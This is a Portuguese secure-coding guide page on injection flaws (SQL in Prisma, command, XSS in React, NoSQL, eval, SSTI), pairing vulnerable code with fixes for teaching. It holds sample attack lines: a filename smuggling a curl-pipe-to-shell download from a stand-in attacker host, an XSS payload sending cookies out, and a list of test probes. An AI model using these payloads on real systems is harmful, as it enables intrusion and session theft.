---
title: "A05: Injeção"
short: "A05: Injeção"
description: Quando a entrada do usuário vira código, de SQL injection no Prisma a XSS no React, injeção de comandos, NoSQL e eval.
order: 5
---

Injeção acontece quando dados vindos do usuário são misturados com código e um interpretador
(banco de dados, shell, navegador, motor de templates, o próprio JavaScript) passa a tratar parte
desses dados como **instrução**. É uma das classes de falha mais antigas e mais exploradas: um único
campo vulnerável pode expor o banco inteiro, executar comandos no servidor ou roubar a sessão de
outros usuários. Em 2025 ela é a A05 e continua incluindo XSS.

> [!IMPORTANT]
> A regra que resolve quase todos os casos: **nunca monte código concatenando strings com dados
> do usuário**. Use APIs que separam código de dados (consultas parametrizadas, arrays de
> argumentos, escape automático de templates) e valide a entrada no servidor.

## SQL injection

### Como funciona

```ts
// A consulta é montada como texto
const sql = `SELECT * FROM "User" WHERE email = '${email}'`;
// Se email = ' OR '1'='1  →  SELECT * FROM "User" WHERE email = '' OR '1'='1'
```

O atacante fecha a aspa e escreve SQL próprio. Com isso ele pode contornar login, ler outras
tabelas com `UNION SELECT`, extrair dados letra por letra (blind SQLi) ou, dependendo do banco e
das permissões, alterar e apagar dados.

### Prisma: `$queryRawUnsafe` versus `$queryRaw`

Os métodos normais do Prisma (`findMany`, `create`, `update`...) já parametrizam tudo. O risco
aparece quando você escreve SQL manual.

```ts
// VULNERÁVEL: string montada por concatenação e passada ao método "Unsafe"
const usuarios = await prisma.$queryRawUnsafe(
  `SELECT id, email FROM "User" WHERE nome ILIKE '%${busca}%'`
);
```

```ts
// CORRIGIDO: $queryRaw com tagged template. Cada ${} vira um parâmetro, não texto
const usuarios = await prisma.$queryRaw`
  SELECT id, email FROM "User" WHERE nome ILIKE ${"%" + busca + "%"}
`;
```

> [!WARNING]
> A diferença está na sintaxe: `$queryRaw` precisa ser usado como **tagged template**
> (`` prisma.$queryRaw`...` ``), sem parênteses. Montar a string antes e passar como variável, ou usar
> `Prisma.raw()` com dados do usuário, volta a ser concatenação. Se você realmente precisar de
> `$queryRawUnsafe`, passe os valores como parâmetros posicionais
> (`$queryRawUnsafe('... WHERE id = $1', id)`) e nunca dentro da string.

Nomes de colunas e direção de ordenação não podem ser parâmetros. Para isso, use allowlist:

```ts
const COLUNAS = { nome: "nome", criadoEm: "criadoEm" } as const;
const coluna = COLUNAS[req.query.ordem as keyof typeof COLUNAS] ?? "criadoEm";
// Melhor ainda: use a API normal do Prisma: orderBy: { [coluna]: "asc" }
```

### Também conta: filtros do ORM com objetos do usuário

Passar um objeto inteiro do corpo da requisição para o `where` permite que o atacante envie
operadores em vez de valores (por exemplo, `{ "email": { "contains": "" } }`). Valide o tipo com
Zod: se o campo deve ser string, ele precisa ser string.

## Injeção de comandos

```ts
import { exec } from "node:child_process";

// VULNERÁVEL: o shell interpreta ; | && $() e companhia
exec(`convert ${nomeArquivo} saida.png`);
// nomeArquivo = "a.jpg; curl https://atacante.exemplo/x.sh | sh"
```

```ts
import { execFile } from "node:child_process";

// CORRIGIDO: sem shell, argumentos passados como array
execFile("convert", [nomeArquivo, "saida.png"]);
```

Melhor ainda é não chamar processos externos com entrada do usuário: prefira bibliotecas nativas
(por exemplo, `sharp` para imagens). Se precisar, valide a entrada com allowlist e use `--` (quando o programa suporta) para que
o valor não seja interpretado como opção do programa.

## Cross-site scripting (XSS)

XSS é injeção no **navegador**: o atacante faz a sua página executar JavaScript dele, no contexto do
seu domínio. Com isso ele pode agir como a vítima, ler dados da página e enviar requisições
autenticadas. Existem três formas principais: **refletido** (o payload vem na própria requisição),
**armazenado** (fica salvo no banco, por exemplo num comentário) e **baseado em DOM** (o JavaScript
do cliente coloca dados no DOM de forma insegura).

### React e `dangerouslySetInnerHTML`

O React escapa automaticamente o que você coloca entre chaves, então `<p>{comentario}</p>` é seguro.
O problema começa quando você desliga essa proteção.

```tsx
// VULNERÁVEL: HTML do usuário renderizado como HTML
<div dangerouslySetInnerHTML={{ __html: comentario.texto }} />
// texto = '<img src=x onerror="fetch(`https://atacante.exemplo/?c=`+document.cookie)">'
```

```tsx
// CORRIGIDO (opção 1): renderizar como texto
<div>{comentario.texto}</div>

// CORRIGIDO (opção 2): se precisa de HTML (editor rico, Markdown), sanitize antes
import DOMPurify from "isomorphic-dompurify";
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(comentario.texto) }} />
```

### `innerHTML` e URLs

```ts
// VULNERÁVEL
elemento.innerHTML = `Olá, ${nome}`;
// CORRIGIDO
elemento.textContent = `Olá, ${nome}`;
```

```tsx
// VULNERÁVEL mesmo no React: href="javascript:alert(1)" executa ao clicar
<a href={perfil.site}>Site</a>

// CORRIGIDO: aceitar apenas http e https
const url = URL.canParse(perfil.site) ? new URL(perfil.site) : null;
const seguro = url && ["http:", "https:"].includes(url.protocol) ? url.href : undefined;
<a href={seguro}>Site</a>
```

> [!TIP]
> Defesa em profundidade contra XSS: escape por padrão (React), sanitização quando precisar de HTML,
> Content Security Policy restritiva e cookies de sessão `HttpOnly`. Veja
> [A02: Configuração incorreta](/fundamentos/owasp-top-10/a02-configuracao-incorreta).

## NoSQL injection

Em MongoDB (com o driver ou Mongoose), o corpo JSON pode trazer operadores em vez de valores:

```ts
// VULNERÁVEL: req.body = { "email": "admin@site.com", "senha": { "$ne": null } }
const user = await db.collection("users").findOne({
  email: req.body.email,
  senha: req.body.senha,
});
```

O filtro vira "senha diferente de null", e o login passa sem senha (o exemplo também ignora hash,
que por si só já é outro problema). A correção é garantir que cada campo seja do tipo esperado:

```ts
// CORRIGIDO
const { email, senha } = z.object({ email: z.string().email(), senha: z.string() }).parse(req.body);
const user = await db.collection("users").findOne({ email });
const ok = user && (await argon2.verify(user.senhaHash, senha));
```

## Injeção de código e de templates

```ts
// VULNERÁVEL: executa qualquer JavaScript enviado pelo usuário
const resultado = eval(req.body.formula);
// Igualmente perigosos: new Function(entrada), setTimeout(stringDoUsuario), vm.runInNewContext
```

```ts
// CORRIGIDO: não execute código. Use um parser restrito para o que você precisa
// (por exemplo, uma biblioteca de expressões matemáticas configurada sem acesso a funções)
```

> [!CAUTION]
> O módulo `vm` do Node **não é** um sandbox de segurança. A própria documentação do Node avisa
> para não usá-lo com código não confiável.

**Server-side template injection (SSTI)** acontece quando o usuário controla o **template** (e não
só os dados) de um motor como EJS, Handlebars, Pug ou Nunjucks. Exemplo: permitir que o cliente
personalize o texto de um e-mail compilando o que ele escreveu como template. Em muitos motores isso
leva a execução de código no servidor. Passe a entrada do usuário apenas como **dados** para
templates fixos.

## Como detectar e testar

**Manualmente:**

- SQL: envie `'`, `"`, `' OR '1'='1`, `' AND SLEEP(5)--` (ou `pg_sleep` no PostgreSQL) e observe
  erros, mudanças no resultado ou atrasos.
- XSS: envie `<b>teste</b>`, `"><img src=x onerror=alert(1)>` e `javascript:alert(1)` em campos que
  aparecem na tela; veja se o HTML é interpretado.
- Comandos: `; id`, `| whoami`, `$(sleep 5)` em campos que podem virar argumento de processo.
- NoSQL: troque valores por objetos (`{"$ne": null}`, `{"$gt": ""}`) no JSON.
- Templates: `{{7*7}}`, `<%= 7*7 %>`, `${7*7}`; se aparecer `49`, há avaliação.

**Ferramentas:** Semgrep e CodeQL encontram `$queryRawUnsafe` com template string, `exec` com
interpolação, `eval`, `dangerouslySetInnerHTML` e `innerHTML` ([SAST](/ferramentas/sast)). Burp e
ZAP testam parâmetros automaticamente ([DAST](/ferramentas/dast)); o `sqlmap` automatiza
exploração de SQLi (use só em laboratório ou com autorização). [Fuzzing](/ferramentas/fuzzing) ajuda
em parsers.

## Como prevenir

- Use consultas parametrizadas ou a API do ORM; em Prisma, `$queryRaw` com tagged template.
- Evite `$queryRawUnsafe`, `$executeRawUnsafe` e `Prisma.raw` com qualquer dado externo.
- Use allowlist para nomes de colunas, tabelas e direção de ordenação.
- Valide tipos e formatos no servidor com schema (Zod), inclusive para impedir objetos onde se
  espera string.
- Use `execFile`/`spawn` sem shell e com array de argumentos; prefira bibliotecas nativas.
- Deixe o React escapar o conteúdo; sanitize com DOMPurify quando precisar renderizar HTML.
- Use `textContent` em vez de `innerHTML`; valide o protocolo de URLs em `href` e `src`.
- Configure uma Content Security Policy.
- Nunca use `eval`, `new Function` ou templates compilados a partir de entrada do usuário.
- Use um usuário de banco com o menor privilégio possível, para limitar o estrago.

## CWEs relacionadas

| CWE | Nome |
|---|---|
| [CWE-89](https://cwe.mitre.org/data/definitions/89.html) | SQL Injection |
| [CWE-78](https://cwe.mitre.org/data/definitions/78.html) | OS Command Injection |
| [CWE-79](https://cwe.mitre.org/data/definitions/79.html) | Cross-site Scripting (XSS) |
| [CWE-943](https://cwe.mitre.org/data/definitions/943.html) | Improper Neutralization of Special Elements in Data Query Logic (NoSQL) |
| [CWE-94](https://cwe.mitre.org/data/definitions/94.html) | Code Injection |
| [CWE-95](https://cwe.mitre.org/data/definitions/95.html) | Eval Injection |
| [CWE-1336](https://cwe.mitre.org/data/definitions/1336.html) | Improper Neutralization of Special Elements Used in a Template Engine (SSTI) |

## Para fixar

- [ ] Sei explicar por que concatenar entrada em SQL é perigoso, com um exemplo de payload.
- [ ] Sei a diferença entre `$queryRaw` com tagged template e `$queryRawUnsafe`.
- [ ] Uso `execFile` com array de argumentos em vez de `exec` com string.
- [ ] Sei quando o React protege contra XSS e quando não (`dangerouslySetInnerHTML`, `href`).
- [ ] Valido tipos no servidor para impedir NoSQL injection.
- [ ] Não uso `eval` nem compilo templates vindos do usuário.

## Para ir além

- [OWASP Top 10:2025 A05 Injection](https://owasp.org/Top10/2025/A05_2025-Injection/)
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP DOM based XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html)
- [OWASP OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
- [OWASP Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html)
- PortSwigger Academy: [SQL injection](https://portswigger.net/web-security/sql-injection),
  [XSS](https://portswigger.net/web-security/cross-site-scripting),
  [OS command injection](https://portswigger.net/web-security/os-command-injection),
  [NoSQL injection](https://portswigger.net/web-security/nosql-injection) e
  [Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
